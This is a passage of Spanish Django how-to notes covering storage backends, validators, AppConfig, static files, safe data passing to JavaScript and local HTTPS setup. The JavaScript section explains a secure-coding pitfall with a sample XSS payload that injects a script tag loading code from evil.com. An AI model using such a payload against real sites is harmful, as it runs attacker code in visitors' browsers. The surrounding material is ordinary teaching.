- La clase debe implementar los métodos ``_open()`` y ``_save()``.

- Además, si tu clase almacena los ficheros localmente, se debe
  sobreescribir el método ``path()``.

- Your storage class must be **deconstructible** so it can be serialized
  when it’s used on a field in a migration. As long as your field has
  arguments that are themselves serializable, you can use the
  django.utils.deconstruct.deconstructible class decorator for this
  (that’s what Django uses on FileSystemStorage).

  By default, the following methods raise ``NotImplementedError`` and
  will typically have to be overridden:

.. code:: python

   Storage.delete()
   Storage.exists()
   Storage.listdir()
   Storage.size()
   Storage.url()

Note however that not all these methods are required and may be
deliberately omitted. As it happens, it is possible to leave each method
unimplemented and still have a working Storage.

By way of example, if listing the contents of certain storage backends
turns out to be expensive, you might decide not to implement
``Storage.listdir()``.

Another example would be a backend that only handles writing to files.
In this case, you would not need to implement any of the above methods.

Ultimately, which of these methods are implemented is up to you. Leaving
some methods unimplemented will result in a partial (possibly broken)
interface.

You’ll also usually want to use hooks specifically designed for custom
storage objects. These are:

.. code:: python

   _open(name, mode='rb')

Required.

Called by ``Storage.open()``, this is the actual mechanism the storage
class uses to open the file. This must return a File object, though in
most cases, you’ll want to return some subclass here that implements
logic specific to the backend storage system.

.. code:: python

   _save(name, content)

Called by ``Storage.save()``. The name will already have gone through
``get_valid_name()`` and ``get_available_name()``, and the content will
be a File object itself.

Should return the actual name of name of the file saved (usually the
name passed in, but if the storage needs to change the file name return
the new name instead).

.. code:: python

   get_valid_name(name)

Returns a filename suitable for use with the underlying storage system.
The name argument passed to this method is either the original filename
sent to the server or, if ``upload_to`` is a callable, the filename
returned by that method after any path information is removed. Override
this to customize how non-standard characters are converted to safe
filenames.

The code provided on Storage retains only alpha-numeric characters,
periods and underscores from the original filename, removing everything
else.

.. code:: python

   get_alternative_name(file_root, file_ext)

Returns an alternative filename based on the ``file_root`` and
``file_ext`` parameters. By default, an underscore plus a random 7
character alphanumeric string is appended to the filename before the
extension.

.. code:: python

   get_available_name(name, max_length=None)

Returns a filename that is available in the storage mechanism, possibly
taking the provided filename into account. The name argument passed to
this method will have already cleaned to a filename valid for the
storage system, according to the ``get_valid_name()`` method described
above.

The length of the filename will not exceed ``max_length``, if provided.
If a free unique filename cannot be found, a ``SuspiciousFileOperation``
exception is raised.

If a file with name already exists, ``get_alternative_name()`` is called
to obtain an alternative name.



Cómo saber que base de datos se corresponde con cada modelo
-----------------------------------------------------------------------

Si usamos *routers* para trabajar con múltiples bases de datos, hay una
forma de preguntar, para un modelo dado y con la configuración definida
en ``settings.DATABASE_ROUTERS``, qué base de datos le corresponde.
Además, la base de datos puede ser diferente según queramos leer o
escribir en ella.

Llamando a ``django.db.router.db_for_read`` y pasándole el modelo, nos
devuelve la entrada en ``settings.DATABASES`` a usar para leer. De forma
equivalente, llamando a ``django.db.router.db_for_write`` con el modelo
nos dirá la entrada correspondiente a la base de datos a usar para
escribir ese modelo.

.. code:: python

   from django.db import router

   from app.models import ModelAlfa

   assert router.db_for_read(ModelAlfa) == 'default'
   assert router.db_for_write(ModelAlfa) == 'default'


Cómo prevenir que el ``save`` de un ModelForm modifique la BD
--------------------------------------------------------------------

A veces queremos hacer un tratamiento previo a una instancia de un
modelo y necesitamos hacerlo **antes** de que se almacene en la base de
datos. La solución es llamar al método ``save`` del formulario usando el
parámetro opcional ``commit``. El parámetro ``commit`` es un valor
booleano que por defecto vale ``True``.

Si llamamos a ``save`` con ``commit`` a ``False``, el formulario crea
una instancia del modelo en memoria, pero **no la salva en la base de
datos**.

Obviamente, es importante que en algún momento posterior salvemos
nosotros la instancia en la base de datos, lo que implica llamar a
``save`` con ``commit`` a ``True``.

Fuente: `Creating forms from models \| Django
documentation <https://docs.djangoproject.com/en/4.1/topics/forms/modelforms/#the-save-method>`__

Cómo serializar un queryset
------------------------------------------------------------------------

Los *QuerySets* se pueden *serializar* con `pickle
<https://docs.python.org/3/library/pickle.html>`__, y esto conlleva que
la consulta es ejecutada y todos los resultados son almacenados también
en la serialización. Esto puede ser útil a efectos de *cachear* el
*queryset*.

Obviamente, al recuperar el resultado, los registros obtenidos pueden
diferir de los almacenados en ese momento en la base de datos.

Si quieres almacenar solo la información necesaria para recrear el
*queryset*, podemos serializar solo la propiedad ``query``. Para recrear
el *queryset*, haríamos algo como esto:

.. code:: python

   import pickle

   qs = MyModel.objects.all()
   qs.query = pickle.loads(s)     # Assuming 's' is the pickled string.

.. warning:: Atención a las versiones

   Como todo lo que se serializa con `pickle`, no se puede compartir
   entre versiones de Python, pero este truco con las queries
   serializadas es aun más estricto: **No se puede compartir estos
   datos entre versiones diferentes de Django**.


Cómo usar las validaciones en los formularios
------------------------------------------------------------------------

Los formularios de Django soportan el uso de unas funciones/clases de
validación, que en la documentación se denominan ``validators``, en
español, validadores. Un **validador** es simplemente una función (o un
objeto *callable*) que acepta un parámetro de entrada y cuyo
comportamiento es:

-  No devuelve nada, si el dato es correcto

-  Eleva la excepción ``ValidationError`` (o una clase derivada de esta)
   si no es correcto. La excepción está definida en
   ``django.core.exceptions``.

Podemos asignar varias validadores a un solo campo. La forma más fácil
es usar el parámetro ``validators``, que acepta una lista de validadores
a aplicar.

El siguiente validador solo acepta valores pares:

.. code:: python

   from django.core.exceptions import ValidationError

   def validate_is_even(value):
       if value % 2 != 0:
           raise ValidationError(f'{value} is not an even number')

El siguiente ejemplo muestra como se añade este validador a un campo de
un formulario:

.. code:: python

   from django import forms

   class MyForm(forms.Form):
       even_field = forms.IntegerField(validators=[validate_is_even])

Los validadores también se pueden aplicar a los modelos:

.. code:: python

   from django.db import models

   class MyModel(models.Model):
       even_field = models.IntegerField(validators=[validate_is_even])

La mayor parte de las clases de campos de formularios tienen una serie
de validadores predefinidos. Por ejemplo ``SlugField`` viene de serie
con el validador ``validate_slug``.

En Django se define la clase ``RegexValidator``, que nos permite crear
un validador a partir de una expresión regular. Para ello instanciaremos
un objeto desde la clase ``RegexValidator``, cuyo constructor acepta los
siguientes parámetros:

-  ``regex``: La expresión regular. Puede ser una cadena de texto o un
   expresión regular ya compilada. El valor por defecto es la cadena
   vacía, lo que no tiene mucha utilidad porque casaría con cualquier
   cosa.

-  ``message``: El mensaje con el que se creara la excepción, en caso de
   ser necesario. Si no se especifica, el valor por defecto es
   ``"Enter a   valid value"``.

-  ``code``: El código de error usado en la excepción en caso de fallo.
   El valor por defecto es ``'invalid'``.

-  ``flags``: Los valores opcionales para la definición de patrón, si lo
   hemos definido con una cadena de texto.

Otras clases generadoras de validadores predefinidas en Django son:

-  ``EmailValidator``. Permite definir opcionalmente una lista de
   dominios válidos con el parámetro ``allowlist``.

-  ``URLValidator``. Permite definir opcionalmente los esquemas
   (``http``/``https``) aceptados.

-  ``MaxValueValidator``

-  ``MinValueValidator``

-  ``MaxLengthVaidator``

-  ``MinLengthVaidator``

-  ``DecimalValidator``

-  ``FileExtensionValidator``

Django tiene varios validadores predefinidos, normalmente usado por
determinados campos que los necesitan por defecto:

-  ``validate_email`` (Una instancia sin parametrizar de
   ``EmailValidator``)

-  ``validate_slug``

-  ``validate_unicode_slug``

-  ``validate_ipv4_address``

-  ``validate_ipv6_address``

-  ``validate_ipv46_address``

-  ``validate_comma_separated_integer_list``

-  ``int_list_validator``

-  ``validate_image_file_extension``

Cómo tener dos aplicaciones con el mismo nombre
------------------------------------------------------------------------

Desde Django 1.7, es obligatorio que las aplicaciones tengan una
**etiqueta única** para identificarlos. Por defecto la etiqueta es el
nombre del módulo, así que si tenemos dos módulos con el mismo nombre,
``foo``, aunque están obviamente en ramas diferentes, tendremos un
error.

La solución es **sobreescribir** la **etiqueta** por defecto. Podemos
hacerlo añadiendo el siguiente código al fichero ``apps.py`` de la
aplicación (Ojo, que el valor importante es ``label``, no ``name``):

.. code:: python

   # foo/apps.py

   from django.apps import AppConfig

   class FooConfig(AppConfig):
       name = 'full.python.path.to.your.app.foo'
       label = 'my.foo'  # <-- this is the important line - change it to anything oth

La finalidad del fichero ``apps.py`` es permitir configurar y definir
determinados parámetros o atributos de la aplicación. Según la
documentación:

   Los objetos de tipo ``AppConfig`` almacenan :term:`metadatos` relativos a
   una aplicación. Algunos de estos valores pueden ser modificados
   definiendo una subclase de ``AppConfig``, mientras que otros se
   definen por Django y son de solo lectura.


En Django 4.x las plantillas se cachean si DEBUG=true
------------------------------------------------------------------------

Todas las plantillas se cachean por defecto en Django a partir de la
versión 4, si el valor de ``settings.DEBUG`` es verdadero.

De las notas de la version 4.1:

   The cached template loader is now enabled in development, when
   ``DEBUG`` is True, and ``OPTIONS['loaders']`` isn’t specified. You
   may specify ``OPTIONS['loaders']`` to override this, if necessary.

La solución es:

.. code:: python

   default_loaders = [
       "django.template.loaders.filesystem.Loader",
       "django.template.loaders.app_directories.Loader",
   ]

   cached_loaders = [("django.template.loaders.cached.Loader", default_loaders)]

   TEMPLATES = [
       {
           "BACKEND": "django.template.backends.django.DjangoTemplates",
           "DIRS": [os.path.join(BASE_DIR, "templates")],
           "OPTIONS": {
               "context_processors": [
                   "django.template.context_processors.debug",
                   "django.template.context_processors.request",
                   "django.contrib.auth.context_processors.auth",
                   "django.contrib.messages.context_processors.messages",
               ],
               "loaders": default_loaders if DEBUG else cached_loaders,
           },
       },
   ]

Fuente: `Django 4.1+ HTML Templates Are Cached by Default with DEBUG =
True — Nick
Janetakis <https://nickjanetakis.com/blog/django-4-1-html-templates-are-cached-by-default-with-debug-true>`__


Cómo incluir etiquetas y filtros propios en el sistema de plantillas
-----------------------------------------------------------------------

Para no tener que usar ``{% load ... %}`` todo el rato.

Podemos añadir nuestros componentes en la opcion ``builtins`` de la
variable ``TEMPLATES``, en el ``settings.py``:

.. code:: py

   TEMPLATES = [
       {
           ...,
           'OPTIONS': {
               'context_processors': [
                   ...
               ],
               'builtins': [
                   'django_components.templatetags.component_tags',
               ]
           },
       },
   ]

Para qué sirve la variable ``STATIC_ROOT``/``STATIC_FILES_DIR``
-----------------------------------------------------------------------

La respuesta es diferente según estemos en desarrollo o en producción.

En desarrollo, ``STATIC_ROOT`` no se usa para nada. Solo se usa en
producción. Cuando estamos en desarrollo (Es decir, cuando
``settings.DEBUG`` está a ``True``) no hace falta ni que la definamos;
Django buscará los contenidos estáticos dentro de la carpeta de la
``app`` y los servirá directamente, cortesía de la magia del comando
``runserver``.

En producción, sin embargo, lo más probable es que queramos servir los
contenidos estáticos usando Nginx o Apache, por ejemplo, ya que es una
forma mucho más eficiente de hacerlo y además descargamos a Django de
ese trabajo. En en estos casos en los que resulta útil ``STATIC_ROOT``.
Nginx o Apache no saben nada del proyecto Django, solo saben que tiene
que servir unos ficheros que están en un determinado directorio.

Si ajustando el valor de ``STATIC_ROOT`` a ese directorio, digamos:

.. code:: python

   STATIC_ROOT = '/algun/directorio/por/ahi/'

Podemos ahora configurar Nginx/Apache para que sirva los contenidos de
ese mismo directorio.

Al ejecutar ``manage.py collectstatic``, Django buscará en todas las
carpetas ``static`` que hay dentro de todas las ``apps`` y los copiará a
la carpeta ``/algun/directorio/por/ahi/``.

La variable ``STATICFILES_DIRS`` sirve para incluir directorios
adicionales que el comando ``collectstatic`` también debe procesar. Una
practica habitual es incluir aquí los contenidos estáticos que sean
comunes a todo el proyecto, por ejemplo ``main/static`` (Suponiendo que
``main`` es la carpeta donde está el fichero ``settings.py``, el
``urls.py`` principal, etc). Esta carpeta **no** es una ``app``, por lo
que simplemente crear una subcarpeta ``static`` no copiará los ficheros
que haya dentro a ``STATIC_ROOT``.

Fuente: `python - Differences between STATICFILES_DIR, STATIC_ROOT and
MEDIA_ROOT - Stack
Overflow <https://stackoverflow.com/questions/24022558/differences-between-staticfiles-dir-static-root-and-media-root>`__


Cómo solucionar que la tabla de sesiones de Django no pare de crecer
------------------------------------------------------------------------

Efectivamente,la tabla de sesiones no se limpia sola, están registradas
todas las sesiones, incluyendo las expiradas, por lo que la tabla no
para de crecer. Esto se puede solucionar bien desde la propia base de
datos (Este ejemplo usa MySQL):

.. code:: sql

   DELETE FROM mydatabase.django_session where expire_date < now()

O, seguramente mejor, usando el comando que define Django expresamente
para esto:

.. code:: shell

   python manage.py clearsessions

Lo mejor es poner uno de estos comandos en nuestro *crontab*, y que se
ejecute cada día, por ejemplo. El comando no borra las sesiones que
sigan activas, solo las que se han caducado.

Fuente: `Why django session table growing automatically - Stack
Overflow <https://stackoverflow.com/questions/71441352/why-django-session-table-growing-automatically>`__


Cómo especificar, para un modelo, el nombre de la tabla en la BD
-----------------------------------------------------------------------

Usando el atributo ``db_table`` de la clase ``Meta`` de modelo:

.. code:: python

   class TempUser(models.Model):
       
       class Meta:
           db_table = "temp_user"

       username = models.CharField(max_length=100)
       first_name = models.CharField(max_length=100)
       last_name = models.CharField(max_length=100)
       ...

Cómo especificar, para un campo de un modelo, su nombre en la BD
-----------------------------------------------------------------------

Con el parámetro ``db_column`` a la hora de definir el campo:

.. code:: python

   class User(models.Model):
       
       login = models.CharField(max_length=100, db_column='username')
       ...


Cómo subir contenido a un campo de tipo FileFied, por programa
-----------------------------------------------------------------------

Podemos usar el objeto ``File`` de ``django.core.files``. Supongamos un
modelo:

.. code:: py

   class MyModel(models.Model):
     document = models.FileField(upload_to=PATH)

Podemos hacer:

.. code:: py

   from django.core.files import File

   doc = MyModel()
   with open(filepath, 'rb') as doc_file:
      doc.document.save(filename, File(doc_file), save=True)
   doc.save()

Fuente: `Programmatically Upload Files in Django - Stack
Overflow <https://stackoverflow.com/questions/1993939/programmatically-upload-files-in-django>`__


Crear un FormField (y Widget por defecto, si fuera necesario) propio
-----------------------------------------------------------------------

Los campos **de formulario** son fáciles de personalizar:

.. code:: py

   class UpperCaseField(forms.CharField):
       def clean(self, value)
           try:
               return value.upper()
           except:
               raise ValidationError

Solo tenemos que crear una nueva clase que derive del campo de
formulario que más se parezca al que necesitamos y reimplementar el
método ``clean()`` para que devuelva el valor y tipo de dato que
necesitamos.

Si tuviéramos que reimplementar también el método ``__init__`` hay que
seguir aceptando todos los parámetros básicos: ``required``, ``label``,
``initial``, ``widget`` y ``help_text``. La forma más sencilla es
llamando a ``super().__init__``.

.. code:: py

   class MyObjectField(forms.ModelChoiceField):
       # in this case, 'value' is a string representing
       # the primary key of a MyObject
       def clean(self, value):
           try:
               return MyObject.objects.get(pk=value)
           except:
               raise ValidationError

De igual manera, hay que tener cuidado al reimplementar ``clean`` porque
este es responsable de llamar a ``to_python()``, ``validate()`` y
``run_validators()``. Lo más seguro es llamar a la super implementación
con ``super().clean(value)``, antes y/o después de lo que tengamos que
hacer nosotros.

Esto es solo para personalizar los campos de formulario. para
personalizar los *Widgets*, se requiere un poco más de trabajo porque
hay que reimplementar unos cuantos métodos más.


Mostrar el mensaje de ayuda (``help``) escribiendo comandos de Django
-----------------------------------------------------------------------

Puedes llamar al método ``self.print_help``. Por ejemplo:

.. code:: python

       def handle(self, *args, **options):
           items = [x.lower() for x in set(args)]
           if not items:
               self.print_help('manage.py', '<your command name>')
               sys.exit(1)

Fuentes:

-  `python - Show help for command from within Django management command
   - Stack
   Overflow <https://stackoverflow.com/questions/58127109/show-help-for-command-from-within-django-management-command>`__

-  `How to Create Custom Django Management
   Commands <https://simpleisbetterthancomplex.com/tutorial/2018/08/27/how-to-create-custom-django-management-commands.html>`__


¿Cuál es la utilidad de la variable ``app_name`` en ``urls.py``?
-----------------------------------------------------------------------

Cuando vamos a hacer un ``include`` de una fichero ``urls.py`` dentro de
otro, hay dos formar de definir el **espacio de nombres** o
**``namespace``**.

Uno es usando el parámetro ``namespace`` en la llamada a ``include``. Si
no se especifica, tomará como valor por defecto el nombre de la
aplicación en la que esta definido el fichero ``urls.py``. Eso implica
que el ``namespace`` de una *app* será por defecto el de la misma
``app``.

El segundo método es definiendo una variable en el fichero ``urls.py``
que se llame ``app_name``, en el mismo *scope* que ``url_patterns``.

El segundo método es ahora mismo el recomendado.

-  `Documentaión de
   Django <https://docs.djangoproject.com/en/dev/topics/http/urls/#url-namespaces-and-included-urlconfs>`__


¿Para qué sirve la clase AppConfig?
-----------------------------------------------------------------------

Django mantiene un **registro de aplicaciones instaladas**. En ese
registro se almacena aspectos de la configuración de cada *app*. El
registro se llama ``apps`` y vive en ``django.apps``:

.. code:: python

   from django.apps import apps
   print(apps.get_app_config('admin').verbose_name)

**No** existe en Django una clase ``Apliccation`` que represente la
*app* en si, pero lo que más se parece serian los objetos que se
almacenan en este repositorio, que son instancias, directas o
indirectas, de ``AppConfig``.

Para configurar una aplicación, tenemos que crear un fichero
``apps.py``, y dentro del mismo definir una clase de ``AppConfig`` (La
utilidad de línea ``startapp`` crea una automáticamente). Para cualquier
entrada en ``INSTALLED_APPS``, si es una especificación de ruta al
estilo Python (Con puntos ``.`` en vez del separador de directorios),
Django busca dentro de esa ruta el fichero ``apps.py`` y, si lo
encuentra, busca que haya una única clase derivada de ``AppConfig``. Si
encuentra una y solo una, se usa esa clase para configurar la
aplicación. Si encuentra varias, Django buscara la que tenga la
propiedad ``default`` a ``True``. Si no se encuentra ninguna, se usará
la clase base ``AppConfig``.

De forma alternativa, podemos tener en la lista ``INSTALLED_APPS``
directamente especificada la clase de configuración. Por ejemplo:

.. code:: python

   INSTALLED_APPS = [
       ...
       'polls.apps.PollsAppConfig',
       ...
   ]

Las características más interesantes que hay que definir en esta clase
son:

-  El **identificador** de la *app*, que definiremos con el atributo
  ``name``

-  El **nombre publido**, que definiremos con ``verbose_name``.

Por ejemplo, si tenemos el fichero ``rock_n_roll/apps.py``:

.. code:: python

   # rock_n_roll/apps.py

   from django.apps import AppConfig

   class RockNRollConfig(AppConfig):
       name = 'rock_n_roll'
       verbose_name = "Rock ’n’ roll"

Cuando Django encuentre la etiqueta ``rock_n_roll``, se usara como
configuración la de esta clase.


Cómo pasar datos de forma segura desde Django a Javascript
-----------------------------------------------------------------------

Hay dos técnicas:

-  Usar atributos en marcas Html para datos sencillos

-  Usar ``json_script`` para datos complejos

La primera idea puede ser la de usar el propio sistema de plantillas de
Django, por ejemplo, haciendo:

.. code:: html

   {# DON’T DO THIS #}
   <script>
       const username = "{{ username }}";
   </script>

Es mejor **evitar esta opción**, excepto para casos muy sencillos.
Django por defecto escapa los valores en las plantillas, así que si
``username`` fuera, por ejemplo ``"Adam <3"``, la salida en la plantilla
sería:

.. code:: html

   <script>
       const username = "Adam &lt;3";
   </script>

Otro peligro relacionado con esto sería la posibilidad de `inyección de
código`_, especialmente si se usan `plantillas literales de
javascript`_, como en el siguiente ejemplo:

.. code:: html

   {# DON’T DO THIS #}
   <script>
       const greeting = `Hi {{ username }}`;
   </script>

Un visitante malicioso podría incluir una comilla invertida para
terminar el literal, y añadir su propio código. Por ejemplo, si el valor
de ``username`` fuera:

.. code:: js

   a`; document.body.appendChild(document.createElement(`script`)).src = `evil.com/js`;`

Entonces la salida final sería:

.. code:: html

   <script>
       const greeting = `Hi a`; document.body.appendChild(document.createElement(`script`)).src = `evil.com/js`;``;
   </script>

El sistema de plantillas de Django está pensado para escapar HTML, no
para Javascript, que tiene un sintaxis mucho más compleja.

Descartado esto, veamos pues las dos opciones que tenemos:

Usar atributos de datos en etiquetas Html
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Para datos simple, se pueden usar `atributos de datos`_, que son
atributos genéricos cuyo nombre debe empezar por ``data-``. Por ejemplo:

.. code:: html

   <script data-username="{{ username }}">
       const data = document.currentScript.dataset;
       const username = data.username;
   </script>

Con ``document.currentScript`` podemos acceder simple y rápidamente a
los atributos de datos del *script* actual. La propiedad ``dataset``
contiene los valores pasados en forma de texto. Esto puede ser usado
también con ficheros en *scripts* de Javascript independientes:

.. code:: html

   {% load static %}
   <script src="{% static 'index.js' %}"
           defer
           data-username="{{ username }}"></script>

Que se leería de la misma manera:

.. code:: js

   const data = document.currentScript.dataset;
   const username = data.username;

.. warning:: Los nombres de los atributos de datos

   La propiedad ``dataset`` convierte de ``kebab-case`` a ``camelCase``.
   Por ejemplo el atributo ``data-full-name`` se accede como
   ``fullName``.  Ojo con eso.

.. warning:: Los atributos de datos son siempre texto

   En ``dataset`` solo hay texto. Si necesitamos pasar a otro tipo de
   datos, como entero o booleano, tenemos que parsearlo nosotros.

No hay límite al numero de atributos de datos que podemos pasarle a un
*script*:

.. code:: html

   {% load static %}
   <script src="{% static 'index.js' %}"
           defer
           data-settings-url="{% url 'settings' %}"
           data-configuration-url="{% url 'configuration' %}"
           data-options-url="{% url 'options' %}"
           data-preferences-url="{% url 'preferences' %}"
           data-setup-url="{% url 'setup' %}"
           ></script>

Pero esto puede ser complicado si tenemos muchos datos, o muy
complicados. Eso nos lleva a la segunda solución.

Usar ``json_script`` para valores complejos
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Podemos pasar valores más complicados (como listas, diccionarios y, en
general, cualquier cosa que se pueda representar en JSON) con el *tag*
de django ``json_script``.

Supongamos que tenemos que pasar el valor:

.. code:: python

   saludos = {'hello': 'world'}

Para dejar estos datos accesibles desde *javascript* los pasaríamos a
través del filtro ``json_script``. La vista, obviamente, necesita los
datos en el contexto:

.. code:: python

   def vista_que_necesita_los_datos(request):
       saludos = {'hello': 'world'}
       return render(request, 'plantilla.html', {
         'saludos': saludos,
         })

Y en la plantilla, en este ejemplo ``plantilla.html``, haríamos:

.. code:: html

    {% load static %}
    ...
    {{ saludos|json_script:"saludos" }}

Esto provoca que la salida de la plantilla sea:

.. code:: html

    <script id="saludos" type="application/json">{"hello": "world"}</script>

El *script* puede ahora *parsear* y obtener esos datos en *javascript*
usando ``JSON.parse()``:

.. code:: javascript

    ...
    const saludos = JSON.parse(document.getElementById('saludos').textContent);
    console.log('saludos:', saludos);

Por seguridad ante `ataques de tipo XSS (Cross-site
scripting) <https://es.wikipedia.org/wiki/Cross-site_scripting>`__, los
caracteres ``<``, ``>`` y ``&`` se escaparán. Por ejemplo, si los datos
fueran:

.. code:: python

   saludos = {'hello': 'world</script>&amp;'}

La salida sería:

.. code:: html

   <script id="saludos" type="application/json">{"hello": "world\\u003C/script\\u003E\\u0026amp;"}</script>

Cómo configurar *Django Debug Toolbar*
-----------------------------------------------------------------------

Después de instalar el paquete con ``pip install django-debug-toolbar``,
hay que realizar los siguientes cambios:

-  Añadir la entrada ``debug_toolbar`` a la variable ``INSTALLED_APPS``,
   en el fichero ``settings.py``.

-  Añadir ``debug_toolbar.middleware.DebugToolbarMiddleware`` a la
   variable ``MIDDLEWARE`` en el fichero ``settings.py``.

-  Añadir ``127.0.0.1`` a la lista ``INTERNAL_IPS`` en el fichero
   ``settings.py``. Es posible que esta variable no haya sido creada. La
   barra de *debug* solo se mostrará en los servidores listados aquí.

-  Añadir una línea en el fichero ``urls.py`` para las rutas del
   paquete:

   .. code:: py

      urlpatterns = [
          ...
          path('__debug__/', include(debug_toolbar.urls)),
          ...
          ]

Cómo hacer que un campo sea de solo lectura en el admin de Django
-----------------------------------------------------------------------

Primero hay que definir el campo con el atributo ``editable=False`` y
luego, en el fichero ``admin.py`` definir el campo como de solo lectura,
usando la variable ``readonly_fields``.

Ejemplo:

.. code:: python

   class PersonData(BaseModel):
       person = models.ForeignKey(Person, editable=False)
       data = models.TextField()

Y en el ``admin.py``:

.. code:: python

   class PersonDataAdmin(admin.ModelAdmin):
       readonly_fields=('person',)


Cómo obtener la URL de la página actual, con parámetros, en la plantilla
------------------------------------------------------------------------

Una forma sencilla en con un *Custom Context Processor*:

.. code:: python

    def get_current_path(request):
        return {
        'current_path': request.get_full_path()
        }

Añadimos la llamada a esta función en la lista ``TEMPLATE_CONTEXT_PROCESSORS``
del fichero ``settings``, y luego podemos acceder desde la platilla:

.. code: django_template

    {{ current_path }}

Fuente: `How to get URL of current page, including parameters`_ - StackOverflow


Evitar sobrecargar de contantes el fichero ``settings.py``
------------------------------------------------------------------------

Al definir un valor de configuración personal, debemos comprobar si
tiene sentido que el valor sea modificable. Si no lo es, entonces no se
trata de una configuración propiamente dicha, sino de una constante, y
sería mejor definirla en el módulo que la utiliza.

Esto permite mantener el archivo de configuración más pequeño y
ordenado.

Por ejemplo, considere este valor:

.. code:: python

    EXAMPLE_API_BASE_URL = "https://api.example.com"

Esta variable define que el código utiliza una URL base constante, por
lo que no es configurable. Por lo tanto, no es necesario que sea parte
de la configuración. Puede colocarse perfectamente dentro del módulo
apropiado, manteniendo así el archivo de configuración conciso.


Cómo modificar un ajuste en el fichero ``settings`` de forma temporal
------------------------------------------------------------------------

Gracias a la flexibilidad de Python, es posible modificar una
configuración en tiempo de ejecución estableciéndola directamente.
Un caso típico es para realizar pruebas. **No** se recomiendo cambiar
directamente los ajustes, es decir, **NO SE RECOMIENDA** hacer
esto:


.. code:: python 

    from django.conf import settings

    settings.DEBUG = True

    def test_whatever(request):
        # testing code asuming settings.DEBUG is true
        ...


Esta forma no activa la señal `django.test.signals.setting_changed` y
los receptores de señales no recibirán ninguna notificación. La
documentación de Django advierte contra este patrón. En vez de esto, hay
que usar el decorador ``django.test.override_settings`` y otras uitilidades relacionadas:

.. code:: python 

    from django.conf import settings
    from django.test import override_settings

    @override_settings(DEBUG=True)
    def test_whatever(self):
        # testing code asuming settings.DEBUG is true
        ...

Fuentes:

- `Django settings patterns to avoid`_ - `Adam Johnson`_


Hacer un campo del modelo obligatorio, pero solo si no es nulo
------------------------------------------------------------------------

Django soporta el crear restricciones de tipo único
(``UniqueConstraints``) con condiciones. Podemos crear una restricción
única que fuere a comprobar la restricción solo si el campo no es nulo (O
cualquier otra condición que queramos). Por ejemplo:

.. code:: python

    from django.db import models
    from django.db.models import Q

    class Ejemplo(models.Model):

        class Meta:
        constraints = [
                models.UniqueConstraint(
                    fields=["serial_number"],
                    condition=~models.Q(serial_number=""),
                    name="unique_serial_number",
                )
            ]

        serial_number = models.CharField(max_length=32, blank=True)
        ...

La condición debe ser verdadera para que se aplique la validación. En este
ejemplo, queremos que se valide que el número de serie es único solo
cuando el valor sea no vacío (Recordemos que Django almacena por defecto
los campos vacíos de texto como una cadena vacía, no como ``NULL``). Por
eso comparamos con la cadena vacía (``models.Q(serial_number="")``) y
luego negamos el resultado (operador ``~``).


Fuente: `Django unique=True except for blank values`_ - StackOverflow

Ejecutar Django con un certificado TLS/SSL para conexiones HTTPS
------------------------------------------------------------------------

Algunos navegadores exigen, para determinadas funcionalidades, que la
conexión sea o bien local o bien mediante HTTPS_ (Acceso al porta papeles,
a la cámara y/o al micrófono, *Web sockets*, geolocalización, etc.).
Pero el servidor de desarrollo siempre corre sobre `HTTP`_. Podemos hacer
que nuestro servidor se ejecute sobre HTTPS siguiendo los siguientes
pasos.


Cómo funcionan los certificados TLS/SSL
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

HTTPS protege los datos de los visitantes de una web, como contraseñas o 
información de tarjetas de crédito.

El protocolo criptográfico `TLS`_ (*Transport Layer Security*) -que
reemplazó a `SSL`_ (*Secure Sockets Layer*)- permite crear una conexión
segura entre un cliente (como un navegador) y un servidor, cifrando los
datos intercambiados.

Funcionan mediante una clave pública (compartida a través del
certificado) y una clave privada (mantenida en secreto por el servidor)
para establecer conexiones cifradas. Estas claves suelen almacenarse en
archivos codificados en `BASE64`_ con extensiones como ``.pem``.

Una **Autoridad de Certificación** (CA, *Certification Authority*) es
una organización de confianza responsable de emitir y gestionar los
certificados digitales utilizados en el cifrado TLS/SSL.  Las
Autoridades de Certificación de confianza verifican la identidad de los
propietarios de los sitios web y firman sus certificados para garantizar
su autenticidad.

Una Autoridad de Certificación de confianza firma el certificado para
verificar la identidad del servidor, y los clientes (como los
navegadores) lo validan comparándolo con el certificado raíz de la
Autoridad de Certificación para garantizar que la conexión sea auténtica
y segura. Los certificados raíz de la CA suelen almacenarse en el
sistema operativo o el navegador y se actualizan periódicamente con las
actualizaciones de software.

Algunas autoridades de certificación conocidas son:

- Let’s Encrypt (certificados gratuitos y automatizados),
- DigiCert,
- GlobalSign,
- Sectigo (anteriormente Comodo).

Para el desarrollo local, se puede usar la sencilla herramienta
``mkcert`` para crear certificados TLS de confianza local y proteger los
entornos de desarrollo sin necesidad de autoridades de certificación
externas. Pronto veremos cómo hacerlo.

Los certificados TLS/SSL se utilizan también para proteger otros
protocolos de comunicación, como :doc:`WebSockets <notes-on-websockets>`
(wss://), FTPS, conexiones a bases de datos, protocolos de correo
electrónico (SMTP, IMAP, POP3) y agentes de mensajería (por ejemplo,
:doc:`Redis <notes-on-redis>`, :doc:`RabbitMQ <notes-on-rabbit-mq>`,
:doc:`Kafka <notes-on-kafka>`).

Instalar ``mkcert``
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Para instalar ``mkcert``, en sistemas basados en Debian:

.. code:: shell

    sudo apt install mkcert

Podemos crear una carpeta `certs` en la carpeta del proyecto Django,
cambiar a esa carpeta y crear las claves públicas y privadas. Es **muy
recomendable** incluir la ruta `certs/` en el fichero ``.gitignore`` (O
cualquier otro mecanismo que tenga nuestro sistema de control de
versiones) para que se ignoren estos ficheros.

.. code:: shell

    mkdir certs
    echo 'certs/' >> .gitignore
    cd certs
    mkcert issi.local

Este debe crear dos ficheros en la carpeta `certs/`:

- ``issi.local.pem`` : Certificado público
- ``issi.local-key.pem`` : Clave privada

Ajustes en el fichero de configuración de Django para usar HTTPS
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Actualizamos los siguientes valores en el fichero ``settings.py``:

.. code:: python

    CSRF_TRUSTED_ORIGINS = [
        "https://issi.local:8000",
